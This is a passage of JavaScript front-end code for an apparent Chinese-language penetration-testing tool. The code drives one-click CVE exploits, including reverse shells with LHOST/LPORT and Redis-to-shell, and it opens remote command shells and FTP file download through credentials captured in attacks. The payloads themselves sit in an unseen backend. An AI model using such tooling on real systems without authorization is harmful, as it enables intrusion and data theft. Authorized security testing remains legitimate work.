  if (serviceName === 'Telnet' || serviceName === 'SSH') {
    buttons.push(`
      <button class="btn btn-primary" style="margin-top: 10px;" onclick="openWebShell('${serviceName}')">
        🖥️ 打开Web Shell
      </button>
    `);
  }

  // SMB - 文件浏览器 (类似FTP)
  if (serviceName === 'SMB') {
    buttons.push(`
      <button class="btn btn-primary" style="margin-top: 10px;" onclick="openSMBBrowser()">
        📁 打开文件浏览器
      </button>
    `);
  }

  // WinRM - Web Shell
  if (serviceName === 'WinRM') {
    buttons.push(`
      <button class="btn btn-primary" style="margin-top: 10px;" onclick="openWebShell('WinRM')">
        🖥️ 打开Web Shell (WinRM)
      </button>
    `);
  }

  // FTP - 文件浏览器
  if (serviceName === 'FTP') {
    buttons.push(`
      <button class="btn btn-primary" style="margin-top: 10px;" onclick="openFTPBrowser()">
        📁 打开文件浏览器
      </button>
    `);
  }

  // 数据库 - 数据库管理器
  if (serviceName === 'MySQL' || serviceName === 'PostgreSQL' || serviceName === 'MSSQL') {
    buttons.push(`
      <button class="btn btn-primary" style="margin-top: 10px;" onclick="openDatabaseManager('${serviceName}')">
        🗄️ 打开数据库管理器
      </button>
    `);
  }

  // Redis - 命令执行 + 利用工具
  if (serviceName === 'Redis' && result.success) {
    buttons.push(`
      <button class="btn btn-primary" style="margin-top: 10px;" onclick="openRedisShell()">
        🖥️ Redis命令执行
      </button>
      <button class="btn btn-danger" style="margin-top: 10px; margin-left: 10px;" onclick="openRedisExploitPanel()">
        💀 获取系统Shell
      </button>
    `);
  }

  // MSRPC - 查看详细信息
  if (serviceName === 'MSRPC') {
    buttons.push(`
      <button class="btn btn-secondary" style="margin-top: 10px;" onclick="showMSRPCDetails()">
        🔍 查看MSRPC详细信息
      </button>
    `);
  }

  // NetBIOS - 查看详细信息和共享
  if (serviceName === 'NetBIOS') {
    buttons.push(`
      <button class="btn btn-secondary" style="margin-top: 10px;" onclick="showNetBIOSDetails()">
        🔍 查看NetBIOS详细信息
      </button>
    `);
    // 如果有共享信息，添加查看共享按钮
    if (result.shares && Array.isArray(result.shares) && result.shares.length > 0) {
      buttons.push(`
        <button class="btn btn-primary" style="margin-top: 10px; margin-left: 10px;" onclick="showNetBIOSShares()">
          📂 查看检测到的共享 (${result.shares.length})
        </button>
      `);
    }
  }

  return buttons.length > 0 ? buttons.join('') : null;
}


// 获取最终扫描结果（扫描完成时调用）
async function fetchFinalHostScanResults(scanId) {
  try {
    console.log('Fetching final results for scan:', scanId);
    const response = await fetch(`${API_BASE}/api/host-scan/${scanId}/results`);
    if (!response.ok) {
      console.error('Failed to fetch final results:', response.status);
      return;
    }

    const result = await response.json();
    console.log('Final results:', result);

    // 更新所有结果
    if (result.services && result.services.length > 0) {
      updateServicesList(result.services);
    }

    if (result.vulnerabilities && result.vulnerabilities.length > 0) {
      console.log('Updating vulnerabilities:', result.vulnerabilities.length);
      updateVulnerabilitiesList(result.vulnerabilities);
    }

    if (result.total_vulnerabilities !== undefined) {
      document.getElementById('vulnCountHost').textContent = result.total_vulnerabilities;
    }

    if (result.duration) {
      hostElements.hostDurationValue.textContent = `${result.duration.toFixed(2)}秒`;
    }

    addHostLog('info', `最终结果: 发现 ${result.total_vulnerabilities || 0} 个漏洞`);
  } catch (error) {
    console.error('Error fetching final results:', error);
  }
}


// ============================================
// CVE一键利用功能
// ============================================

// 存储当前扫描目标
let currentScanTarget = '';

// 显示exploit选项
async function showExploitOptions(cveId, vulnIndex) {
  try {
    // 获取可用exploits
    const response = await fetch(`${API_BASE}/api/cve/${cveId}/exploits`);
    const data = await response.json();

    if (!data.has_exploits || data.exploits.length === 0) {
      // 创建提示对话框
      const modal = document.createElement('div');
      modal.className = 'modal active';
      modal.innerHTML = `
        <div class="modal-content">
          <div class="modal-header">
            <h2>⚠️ 暂无可用Exploit</h2>
            <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
          </div>
          <div style="padding: 20px;">
            <p style="color: #aaa; margin-bottom: 15px;">
              此CVE (${cveId}) 暂时没有可直接执行的exploit。
            </p>
            <p style="color: #aaa; margin-bottom: 15px;">
              <strong>可用的exploit类型：</strong>
            </p>
            <ul style="color: #aaa; margin-left: 20px;">
              <li>Apache路径遍历漏洞 (CVE-2021-41773, CVE-2021-42013)</li>
              <li>PHP CGI RCE (CVE-2024-4577)</li>
              <li>Shellshock (CVE-2014-6271)</li>
              <li>Log4Shell (CVE-2021-44228)</li>
            </ul>
            <p style="color: #ffa500; margin-top: 15px;">
              💡 提示：对于Windows漏洞（如EternalBlue），建议使用Metasploit手动利用。
            </p>
          </div>
          <div class="form-actions">
            <button class="btn btn-primary" onclick="this.closest('.modal').remove()">知道了</button>
          </div>
        </div>
      `;
      document.body.appendChild(modal);
      return;
    }

    // 创建exploit选择对话框
    const modal = document.createElement('div');
    modal.className = 'modal active';
    modal.id = 'exploitModal';

    const exploitsHtml = data.exploits.map((exp, idx) => `
      <div class="exploit-option" style="border: 1px solid #444; padding: 15px; margin: 10px 0; border-radius: 8px; background: #2a2a2a;">
        <h4 style="color: #ff6b6b; margin: 0 0 10px 0;">🔥 ${exp.name}</h4>
        <p style="color: #aaa; margin: 5px 0;">${exp.description}</p>
        <div style="margin: 10px 0;">
          <span style="background: #444; padding: 4px 8px; border-radius: 4px; font-size: 12px;">
            ${exp.payload_type === 'shell' ? '🐚 反弹Shell' :
        exp.payload_type === 'rce' ? '💻 命令执行' :
          exp.payload_type === 'file_read' ? '📄 文件读取' : '🔓 认证绕过'}
          </span>
        </div>
        ${exp.requires_lhost || exp.requires_lport ? `
          <div style="margin: 10px 0; padding: 10px; background: #1a1a1a; border-radius: 4px;">
            ${exp.requires_lhost ? `
              <div style="margin: 5px 0;">
                <label style="color: #aaa; font-size: 12px;">本地IP (LHOST):</label>
                <input type="text" id="lhost_${idx}" class="form-input" placeholder="自动检测" style="width: 100%; margin-top: 5px;">
              </div>
            ` : ''}
            ${exp.requires_lport ? `
              <div style="margin: 5px 0;">
                <label style="color: #aaa; font-size: 12px;">本地端口 (LPORT):</label>
                <input type="number" id="lport_${idx}" class="form-input" value="4444" style="width: 100%; margin-top: 5px;">
              </div>
            ` : ''}
          </div>
        ` : ''}
        <div style="display: flex; gap: 10px; margin-top: 10px;">
          <button class="btn btn-danger" onclick="executeExploit('${cveId}', ${idx}, ${vulnIndex})" style="flex: 1;">
            ⚡ 执行Exploit
          </button>
          <button class="btn btn-secondary" onclick="showExploitCommand('${cveId}', ${idx})" style="flex: 1;">
            📋 查看命令
          </button>
        </div>
        <div id="exploitStatus_${idx}" style="margin-top: 10px;"></div>
      </div>
    `).join('');

    modal.innerHTML = `
      <div class="modal-content modal-large">
        <div class="modal-header">
          <h2>🔥 选择Exploit - ${cveId}</h2>
          <button class="btn-close" onclick="closeExploitModal()">×</button>
        </div>
        <div style="padding: 20px;">
          <div style="background: #ff6b6b; color: white; padding: 15px; border-radius: 8px; margin-bottom: 20px;">
            <strong>⚠️ 警告：</strong> 仅用于授权的渗透测试！未经授权的攻击是违法的！
          </div>
          ${exploitsHtml}
        </div>
        <div class="form-actions">
          <button class="btn btn-secondary" onclick="closeExploitModal()">关闭</button>
        </div>
      </div>
    `;

    document.body.appendChild(modal);

  } catch (error) {
    console.error('获取exploits失败:', error);
    alert('获取exploits失败: ' + error.message);
  }
}
window.showExploitOptions = showExploitOptions;

// 执行exploit
async function executeExploit(cveId, exploitIndex, vulnIndex) {
  const statusDiv = document.getElementById(`exploitStatus_${exploitIndex}`);
  statusDiv.style.display = 'block';
  statusDiv.innerHTML = '<div style="color: #ffa500;">⏳ 正在执行exploit...</div>';

  try {
    // 获取参数
    const lhostInput = document.getElementById(`lhost_${exploitIndex}`);
    const lportInput = document.getElementById(`lport_${exploitIndex}`);

    const lhost = lhostInput ? lhostInput.value : null;
    const lport = lportInput ? parseInt(lportInput.value) : null;

    // 获取目标地址
    const target = hostScanState.currentTarget || '127.0.0.1';

    // 执行exploit
    const response = await fetch(`${API_BASE}/api/cve/exploit`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        cve_id: cveId,
        exploit_index: exploitIndex,
        target: target,
        lhost: lhost,
        lport: lport,
        timeout: 30
      })
    });

    const result = await response.json();

    if (result.success) {
      statusDiv.innerHTML = `
        <div style="background: #10b981; color: white; padding: 15px; border-radius: 8px;">
          <strong>✅ Exploit执行成功！</strong>
          ${result.payload_type === 'shell' ? '<p>🐚 Shell已获取！检查你的监听器。</p>' : ''}
          ${result.output ? `
            <div style="margin-top: 10px;">
              <strong>输出:</strong>
              <pre style="background: rgba(0,0,0,0.3); padding: 10px; border-radius: 4px; overflow-x: auto; max-height: 200px;">${escapeHtml(result.output)}</pre>
            </div>
          ` : ''}
        </div>
      `;

      addHostLog('success', `✅ Exploit执行成功: ${cveId}`);
    } else {
      statusDiv.innerHTML = `
        <div style="background: #ef4444; color: white; padding: 15px; border-radius: 8px;">
          <strong>❌ Exploit执行失败</strong>
          <p>${escapeHtml(result.error || '未知错误')}</p>
          ${result.output ? `
            <div style="margin-top: 10px;">
              <strong>输出:</strong>
              <pre style="background: rgba(0,0,0,0.3); padding: 10px; border-radius: 4px; overflow-x: auto; max-height: 200px;">${escapeHtml(result.output)}</pre>
            </div>
          ` : ''}
        </div>
      `;

      addHostLog('error', `❌ Exploit执行失败: ${cveId} - ${result.error}`);
    }

  } catch (error) {
    statusDiv.innerHTML = `
      <div style="background: #ef4444; color: white; padding: 15px; border-radius: 8px;">
        <strong>❌ 执行失败</strong>
        <p>${escapeHtml(error.message)}</p>
      </div>
    `;
    console.error('Exploit执行失败:', error);
  }
}
window.executeExploit = executeExploit;

// 显示exploit命令
async function showExploitCommand(cveId, exploitIndex) {
  try {
    const lhostInput = document.getElementById(`lhost_${exploitIndex}`);
    const lportInput = document.getElementById(`lport_${exploitIndex}`);

    const lhost = lhostInput ? lhostInput.value : null;
    const lport = lportInput ? parseInt(lportInput.value) : null;
    const target = hostScanState.currentTarget || '127.0.0.1';

    const response = await fetch(
      `${API_BASE}/api/cve/${cveId}/exploit/${exploitIndex}/command?target=${target}` +
      (lhost ? `&lhost=${lhost}` : '') +
      (lport ? `&lport=${lport}` : '')
    );

    const data = await response.json();

    const commandModal = document.createElement('div');
    commandModal.className = 'modal active';
    commandModal.innerHTML = `
      <div class="modal-content">
        <div class="modal-header">
          <h2>📋 Exploit命令</h2>
          <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
        </div>
        <div style="padding: 20px;">
          <p style="color: #aaa; margin-bottom: 10px;">手动执行此命令：</p>
          <pre style="background: #1a1a1a; padding: 15px; border-radius: 8px; overflow-x: auto; color: #10b981;">${escapeHtml(data.command)}</pre>
          <button class="btn btn-primary" onclick="copyToClipboard('${escapeHtml(data.command).replace(/'/g, "\\'")}'); this.textContent='✅ 已复制'" style="margin-top: 10px;">
            📋 复制命令
          </button>
        </div>
      </div>
    `;

    document.body.appendChild(commandModal);

  } catch (error) {
    alert('获取命令失败: ' + error.message);
  }
}
window.showExploitCommand = showExploitCommand;

// 关闭exploit模态框
function closeExploitModal() {
  const modal = document.getElementById('exploitModal');
  if (modal) {
    modal.remove();
  }
}
window.closeExploitModal = closeExploitModal;

// 复制到剪贴板
function copyToClipboard(text) {
  const textarea = document.createElement('textarea');
  textarea.value = text;
  document.body.appendChild(textarea);
  textarea.select();
  document.execCommand('copy');
  document.body.removeChild(textarea);
}
window.copyToClipboard = copyToClipboard;



// ============================================
// 扫描历史功能
// ============================================

// 加载扫描历史
async function loadScanHistory() {
  try {
    const response = await fetch(`${API_BASE}/api/host-scan/history?limit=50`);
    const data = await response.json();

    if (data.success && data.history) {
      displayScanHistory(data.history);
    }
  } catch (error) {
    console.error('加载扫描历史失败:', error);
  }
}

// 显示扫描历史
function displayScanHistory(history) {
  const historyList = document.getElementById('scanHistoryList');
  if (!historyList) return;

  if (history.length === 0) {
    historyList.innerHTML = '<div class="empty-state">暂无扫描历史</div>';
    return;
  }

  historyList.innerHTML = '';

  history.forEach(scan => {
    const item = document.createElement('div');
    item.className = 'history-item';

    const statusClass = {
      'completed': 'success',
      'failed': 'error',
      'stopped': 'warning',
      'running': 'info'
    }[scan.status] || 'info';

    const statusText = {
      'completed': '✅ 完成',
      'failed': '❌ 失败',
      'stopped': '⏸️ 已停止',
      'running': '⏳ 进行中'
    }[scan.status] || scan.status;

    const startTime = scan.start_time ? new Date(scan.start_time).toLocaleString('zh-CN') : '-';
    const duration = scan.end_time && scan.start_time ?
      ((new Date(scan.end_time) - new Date(scan.start_time)) / 1000).toFixed(1) + '秒' : '-';

    item.innerHTML = `
      <div class="history-header">
        <span class="history-target">${escapeHtml(scan.target)}</span>
        <span class="history-status ${statusClass}">${statusText}</span>
      </div>
      <div class="history-info">
        <span>🕐 ${startTime}</span>
        <span>⏱️ ${duration}</span>
        <span>🐛 ${scan.total_vulnerabilities || 0}个漏洞</span>
        ${scan.critical_vulnerabilities > 0 ? `<span style="color: #ff6b6b;">🔥 ${scan.critical_vulnerabilities}严重</span>` : ''}
      </div>
      <div class="history-actions">
        <button class="btn btn-small btn-primary" onclick="loadHistoryScan('${scan.scan_id}')">
          📋 查看详情
        </button>
        <button class="btn btn-small btn-secondary" onclick="deleteHistoryScan('${scan.scan_id}')">
          🗑️ 删除
        </button>
      </div>
    `;

    historyList.appendChild(item);
  });
}

// 加载历史扫描详情
async function loadHistoryScan(scanId) {
  try {
    const response = await fetch(`${API_BASE}/api/host-scan/history/${scanId}`);
    const scan = await response.json();

    // 更新主机信息
    if (hostElements.hostTargetValue) {
      hostElements.hostTargetValue.textContent = scan.target;
    }
    if (hostElements.hostStatusValue) {
      hostElements.hostStatusValue.textContent = scan.host_status === 'up' ? '在线' : '离线';
      hostElements.hostStatusValue.className = `host-info-value host-status ${scan.host_status}`;
    }
    if (hostElements.hostOSValue && scan.os_info) {
      hostElements.hostOSValue.textContent = `${scan.os_info.os_name} (${scan.os_info.confidence}%)`;
    }
    if (hostElements.hostDurationValue) {
      hostElements.hostDurationValue.textContent = `${scan.duration.toFixed(2)}秒`;
    }

    // 更新端口列表
    if (scan.open_ports && scan.open_ports.length > 0) {
      const portsList = document.getElementById('portsList');
      if (portsList) {
        portsList.innerHTML = '';
        scan.open_ports.forEach(port => {
          addPortToList(port);
        });
      }
    }

    // 更新服务列表
    if (scan.services && scan.services.length > 0) {
      const servicesList = document.getElementById('servicesList');
      if (servicesList) {
        servicesList.innerHTML = '';
        scan.services.forEach(service => {
          const serviceItem = document.createElement('div');
          serviceItem.className = 'service-item';
          serviceItem.innerHTML = `
            <div class="service-port">${service.port}/${service.protocol || 'tcp'}</div>
            <div class="service-name">${service.service_name}</div>
            <div class="service-version">${service.version || '-'}</div>
          `;
          servicesList.appendChild(serviceItem);
        });
      }
    }

    // 更新漏洞列表
    if (scan.cves && scan.cves.length > 0) {
      updateVulnerabilitiesList(scan.cves);
    }

    // 关闭历史模态框
    closeHistoryModal();

    addHostLog('info', `已加载历史扫描: ${scan.target} (${scanId})`);

  } catch (error) {
    console.error('加载历史扫描失败:', error);
    alert('加载历史扫描失败: ' + error.message);
  }
}
window.loadHistoryScan = loadHistoryScan;

// 删除历史扫描
async function deleteHistoryScan(scanId) {
  if (!confirm('确定要删除这条扫描记录吗？')) {
    return;
  }

  try {
    const response = await fetch(`${API_BASE}/api/host-scan/history/${scanId}`, {
      method: 'DELETE'
    });

    const data = await response.json();

    if (data.success) {
      // 重新加载历史列表
      loadScanHistory();
      addHostLog('info', '扫描记录已删除');
    } else {
      alert('删除失败');
    }

  } catch (error) {
    console.error('删除历史扫描失败:', error);
    alert('删除失败: ' + error.message);
  }
}
window.deleteHistoryScan = deleteHistoryScan;

// 显示历史模态框
function showHistoryModal() {
  const modal = document.getElementById('scanHistoryModal');
  if (modal) {
    modal.classList.add('active');
    loadScanHistory();
  }
}
window.showHistoryModal = showHistoryModal;

// 关闭历史模态框
function closeHistoryModal() {
  const modal = document.getElementById('scanHistoryModal');
  if (modal) {
    modal.classList.remove('active');
  }
}
window.closeHistoryModal = closeHistoryModal;

// 页面加载时加载历史记录
if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', () => {
    // 添加历史按钮点击事件
    const historyBtn = document.getElementById('hostHistoryBtn');
    if (historyBtn) {
      historyBtn.addEventListener('click', showHistoryModal);
    }
  });
} else {
  // 添加历史按钮点击事件
  const historyBtn = document.getElementById('hostHistoryBtn');
  if (historyBtn) {
    historyBtn.addEventListener('click', showHistoryModal);
  }
}


// ============ 交互式界面功能 ============

// 打开Web Shell (Telnet/SSH)
function openWebShell(serviceType) {
  const creds = window.lastAttackCredentials;
  if (!creds) {
    alert('无法获取凭据信息');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header">
        <h2>🖥️ Web Shell - ${serviceType} (${creds.host}:${creds.port})</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
        <div style="background: #1e293b; border-radius: 8px; padding: 15px; margin-bottom: 15px;">
          <div style="color: #94a3b8; font-size: 12px; margin-bottom: 10px;">
            连接信息: ${creds.username}@${creds.host}
          </div>
          <div id="shellOutput" style="background: #0f172a; color: #22c55e; font-family: 'Courier New', monospace; font-size: 14px; padding: 15px; border-radius: 4px; height: 400px; overflow-y: auto; white-space: pre-wrap;"></div>
        </div>
        <div style="display: flex; gap: 10px;">
          <input type="text" id="shellCommand" placeholder="输入命令..." style="flex: 1; background: #1e293b; border: 1px solid #334155; color: white; padding: 10px; border-radius: 4px;" />
          <button class="btn btn-primary" onclick="executeShellCommand('${serviceType}')">执行</button>
          <button class="btn btn-secondary" onclick="clearShellOutput()">清空</button>
        </div>
        <div style="margin-top: 10px; font-size: 12px; color: #94a3b8;">
          💡 提示: 按Enter键快速执行命令
        </div>
      </div>
    </div>
  `;

  document.body.appendChild(modal);

  // 添加Enter键监听
  const input = document.getElementById('shellCommand');
  input.addEventListener('keypress', (e) => {
    if (e.key === 'Enter') {
      executeShellCommand(serviceType);
    }
  });

  input.focus();

  // 显示欢迎信息
  const output = document.getElementById('shellOutput');
  output.textContent = `Web Shell 已连接到 ${creds.host}:${creds.port}\n`;
  output.textContent += `用户: ${creds.username}\n`;
  output.textContent += `\n输入命令开始操作...\n\n`;
}
window.openWebShell = openWebShell;

// 执行Shell命令
async function executeShellCommand(serviceType) {
  const input = document.getElementById('shellCommand');
  const output = document.getElementById('shellOutput');
  const command = input.value.trim();

  if (!command) return;

  const creds = window.lastAttackCredentials;

  // 显示命令
  output.textContent += `$ ${command}\n`;
  output.scrollTop = output.scrollHeight;

  // 清空输入
  input.value = '';

  try {
    // 调用后端API执行命令
    let apiEndpoint = '';
    let body = {};

    if (serviceType === 'Telnet') {
      apiEndpoint = '/api/telnet/exploit';
      body = {
        host: creds.host,
        port: creds.port,
        username: creds.username,
        password: creds.password,
        commands: [command],
        timeout: 10
      };
    } else if (serviceType === 'SSH') {
      apiEndpoint = '/api/ssh/exploit';
      body = {
        host: creds.host,
        port: creds.port,
        username: creds.username,
        password: creds.password,
        commands: [command],
        timeout: 10
      };
    } else if (serviceType === 'SMB') {
      apiEndpoint = '/api/windows/smb/execute';
      body = {
        host: creds.host,
        username: creds.username,
        password: creds.password,
        command: command,
        timeout: 30
      };
    } else if (serviceType === 'WinRM') {
      apiEndpoint = '/api/windows/winrm/execute';
      body = {
        host: creds.host,
        port: creds.port,
        username: creds.username,
        password: creds.password,
        command: command,
        timeout: 30
      };
    }

    const response = await fetch(`${API_BASE}${apiEndpoint}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });

    const result = await response.json();

    if (result.success) {
      // 显示输出
      output.textContent += result.output || '(无输出)\n';
    } else {
      output.textContent += `错误: ${result.error || result.message}\n`;
    }

    output.textContent += '\n';
    output.scrollTop = output.scrollHeight;

  } catch (error) {
    output.textContent += `执行失败: ${error.message}\n\n`;
    output.scrollTop = output.scrollHeight;
  }

  input.focus();
}
window.executeShellCommand = executeShellCommand;

// 清空Shell输出
function clearShellOutput() {
  const output = document.getElementById('shellOutput');
  output.textContent = '';
}
window.clearShellOutput = clearShellOutput;

// 打开FTP文件浏览器
function openFTPBrowser() {
  const creds = window.lastAttackCredentials;
  if (!creds) {
    alert('无法获取凭据信息');
    return;
  }

  // 创建模态框
  const modal = document.createElement('div');
  modal.className = 'modal active';
  modal.innerHTML = `
    <div class="modal-content modal-large" style="max-width: 900px;">
      <div class="modal-header">
        <h2>📁 FTP文件浏览器 - ${creds.host}:${creds.port}</h2>
        <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
      </div>
      <div style="padding: 20px;">
        <div style="background: #1e293b; border-radius: 8px; padding: 15px; margin-bottom: 15px;">
          <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 15px;">
            <span style="color: #94a3b8;">当前路径:</span>
            <input type="text" id="ftpCurrentPath" value="/" readonly style="flex: 1; background: #0f172a; border: 1px solid #334155; color: white; padding: 8px; border-radius: 4px;" />
            <button class="btn btn-secondary" onclick="ftpNavigate('/')">🏠 根目录</button>
            <button class="btn btn-secondary" onclick="ftpNavigate('..')">⬆️ 上级</button>
            <button class="btn btn-primary" onclick="ftpRefresh()">🔄 刷新</button>
          </div>
          <div id="ftpFileList" style="background: #0f172a; border-radius: 4px; padding: 15px; min-height: 400px; max-height: 500px; overflow-y: auto;">
            <div style="text-align: center; color: #94a3b8; padding: 20px;">
              加载中...
            </div>
          </div>
        </div>
        <div style="font-size: 12px; color: #94a3b8;">
          💡 提示: 点击文件夹进入，点击文件查看内容
        </div>
      </div>
    </div>
  `;

  document.body.appendChild(modal);

  // 初始加载
  ftpRefresh();
}
window.openFTPBrowser = openFTPBrowser;

// FTP导航
async function ftpNavigate(path) {
  const currentPath = document.getElementById('ftpCurrentPath');

  if (path === '..') {
    // 上级目录
    const parts = currentPath.value.split('/').filter(p => p);
    parts.pop();
    path = '/' + parts.join('/');
  } else if (!path.startsWith('/')) {
    // 相对路径
    path = currentPath.value + '/' + path;
  }

  // 规范化路径
  path = path.replace(/\/+/g, '/');
  if (!path.startsWith('/')) path = '/' + path;

  currentPath.value = path;
  await ftpRefresh();
}
window.ftpNavigate = ftpNavigate;

// FTP刷新
async function ftpRefresh() {
  const creds = window.lastAttackCredentials;
  const fileList = document.getElementById('ftpFileList');
  const currentPath = document.getElementById('ftpCurrentPath').value;

  fileList.innerHTML = '<div style="text-align: center; color: #94a3b8; padding: 20px;">加载中...</div>';

  try {
    const response = await fetch(`${API_BASE}/api/ftp/list`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        username: creds.username,
        password: creds.password,
        path: currentPath,
        timeout: 10
      })
    });

    const result = await response.json();

    if (result.success && result.files) {
      let html = '<div style="display: grid; gap: 8px;">';

      result.files.forEach(file => {
        const isDir = file.type === 'dir';
        const icon = isDir ? '📁' : '📄';
        const action = isDir ? `ftpNavigate('${file.name}')` : `ftpViewFile('${file.name}')`;

        html += `
          <div onclick="${action}" style="display: flex; align-items: center; gap: 10px; padding: 10px; background: rgba(59, 130, 246, 0.1); border-radius: 4px; cursor: pointer; transition: all 0.2s;" onmouseover="this.style.background='rgba(59, 130, 246, 0.2)'" onmouseout="this.style.background='rgba(59, 130, 246, 0.1)'">
            <span style="font-size: 20px;">${icon}</span>
            <span style="flex: 1; font-family: monospace; color: white;">${escapeHtml(file.name)}</span>
            ${file.size ? `<span style="color: #94a3b8; font-size: 12px;">${formatFileSize(file.size)}</span>` : ''}
            ${!isDir ? `<button class="btn btn-small btn-secondary" onclick="event.stopPropagation(); ftpDownloadFile('${file.name}')">⬇️ 下载</button>` : ''}
          </div>
        `;
      });

      html += '</div>';

      if (result.files.length === 0) {
        html = '<div style="text-align: center; color: #94a3b8; padding: 20px;">此目录为空</div>';
      }

      fileList.innerHTML = html;
    } else {
      fileList.innerHTML = `<div style="text-align: center; color: #ef4444; padding: 20px;">加载失败: ${result.error || result.message}</div>`;
    }
  } catch (error) {
    fileList.innerHTML = `<div style="text-align: center; color: #ef4444; padding: 20px;">加载失败: ${error.message}</div>`;
  }
}
window.ftpRefresh = ftpRefresh;

// FTP查看文件
async function ftpViewFile(filename) {
  const creds = window.lastAttackCredentials;
  const currentPath = document.getElementById('ftpCurrentPath').value;

  // 创建加载提示
  const loadingModal = document.createElement('div');
  loadingModal.className = 'modal active';
  loadingModal.innerHTML = `
    <div class="modal-content">
      <div style="padding: 40px; text-align: center;">
        <div style="font-size: 48px; margin-bottom: 20px;">📄</div>
        <div style="color: #94a3b8;">正在读取文件: ${escapeHtml(filename)}</div>
      </div>
    </div>
  `;
  document.body.appendChild(loadingModal);

  try {
    const response = await fetch(`${API_BASE}/api/ftp/read`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        username: creds.username,
        password: creds.password,
        path: currentPath,
        filename: filename,
        timeout: 10
      })
    });

    const result = await response.json();

    // 移除加载提示
    loadingModal.remove();

    if (result.success) {
      // 创建文件查看器
      const viewModal = document.createElement('div');
      viewModal.className = 'modal active';
      viewModal.innerHTML = `
        <div class="modal-content modal-large" style="max-width: 900px;">
          <div class="modal-header">
            <h2>📄 ${escapeHtml(filename)}</h2>
            <button class="btn-close" onclick="this.closest('.modal').remove()">×</button>
          </div>
          <div style="padding: 20px;">
            <div style="background: #1e293b; border-radius: 8px; padding: 15px; margin-bottom: 15px;">
              <div style="color: #94a3b8; font-size: 12px; margin-bottom: 10px;">
                文件大小: ${formatFileSize(result.size)} | 路径: ${escapeHtml(currentPath)}/${escapeHtml(filename)}
              </div>
              <pre style="background: #0f172a; color: #e2e8f0; font-family: 'Courier New', monospace; font-size: 13px; padding: 15px; border-radius: 4px; max-height: 500px; overflow: auto; white-space: pre-wrap; word-wrap: break-word;">${escapeHtml(result.content)}</pre>
            </div>
            <div style="display: flex; gap: 10px;">
              <button class="btn btn-primary" onclick="copyFileContent('${escapeHtml(filename)}', \`${escapeHtml(result.content).replace(/`/g, '\\`')}\`)">📋 复制内容</button>
              <button class="btn btn-secondary" onclick="this.closest('.modal').remove()">关闭</button>
            </div>
          </div>
        </div>
      `;
      document.body.appendChild(viewModal);
    } else {
      alert(`读取失败: ${result.error || '未知错误'}`);
    }
  } catch (error) {
    loadingModal.remove();
    alert(`读取失败: ${error.message}`);
  }
}
window.ftpViewFile = ftpViewFile;

// 复制文件内容
function copyFileContent(filename, content) {
  navigator.clipboard.writeText(content).then(() => {
    const toast = document.createElement('div');
    toast.style.cssText = `
      position: fixed;
      top: 20px;
      right: 20px;
      background: #10b981;
      color: white;
      padding: 12px 20px;
      border-radius: 8px;
      box-shadow: 0 4px 6px rgba(0,0,0,0.1);
      z-index: 10000;
    `;
    toast.textContent = `✅ 已复制 ${filename} 的内容`;
    document.body.appendChild(toast);

    setTimeout(() => toast.remove(), 2000);
  }).catch(err => {
    alert('复制失败');
  });
}
window.copyFileContent = copyFileContent;

// FTP下载文件
async function ftpDownloadFile(filename) {
  const creds = window.lastAttackCredentials;
  const currentPath = document.getElementById('ftpCurrentPath').value;

  // 创建加载提示
  const loadingToast = document.createElement('div');
  loadingToast.style.cssText = `
    position: fixed;
    top: 20px;
    right: 20px;
    background: #3b82f6;
    color: white;
    padding: 12px 20px;
    border-radius: 8px;
    box-shadow: 0 4px 6px rgba(0,0,0,0.1);
    z-index: 10000;
  `;
  loadingToast.innerHTML = `
    <div style="display: flex; align-items: center; gap: 10px;">
      <div style="width: 16px; height: 16px; border: 2px solid white; border-top-color: transparent; border-radius: 50%; animation: spin 1s linear infinite;"></div>
      <span>正在下载 ${escapeHtml(filename)}...</span>
    </div>
  `;
  document.body.appendChild(loadingToast);

  try {
    const response = await fetch(`${API_BASE}/api/ftp/download`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        host: creds.host,
        port: creds.port,
        username: creds.username,
        password: creds.password,
        path: currentPath,
        filename: filename,
        timeout: 10
      })
    });

    const result = await response.json();

    // 移除加载提示
    loadingToast.remove();

    if (result.success) {
      // 将base64转换为Blob并下载
      const binaryString = atob(result.content);
      const bytes = new Uint8Array(binaryString.length);
      for (let i = 0; i < binaryString.length; i++) {
        bytes[i] = binaryString.charCodeAt(i);
      }
      const blob = new Blob([bytes]);

      // 创建下载链接
      const url = window.URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url;
      a.download = filename;
      document.body.appendChild(a);
      a.click();
      document.body.removeChild(a);
      window.URL.revokeObjectURL(url);

      // 显示成功提示
      const successToast = document.createElement('div');
      successToast.style.cssText = `
        position: fixed;
        top: 20px;
        right: 20px;
        background: #10b981;
        color: white;
        padding: 12px 20px;
        border-radius: 8px;
        box-shadow: 0 4px 6px rgba(0,0,0,0.1);
        z-index: 10000;
      `;
      successToast.textContent = `✅ 下载成功: ${filename} (${formatFileSize(result.size)})`;
      document.body.appendChild(successToast);

      setTimeout(() => successToast.remove(), 3000);
    } else {
      alert(`下载失败: ${result.error || '未知错误'}`);
    }
  } catch (error) {
    loadingToast.remove();
    alert(`下载失败: ${error.message}`);
  }
}
window.ftpDownloadFile = ftpDownloadFile;

// ============================================================================
// SMB文件浏览器 (类似FTP)
// ============================================================================

// 打开SMB文件浏览器
function openSMBBrowser() {
  const creds = window.lastAttackCredentials;
  if (!creds) {
    alert('无法获取凭据信息');
    return;
  }

  // 获取共享列表（从攻击结果中）
  const shares = window.lastAttackResult?.shares || [];
  
  // 构建共享选项
  let shareOptions = '';
  
  // 如果有检测到的共享，使用它们
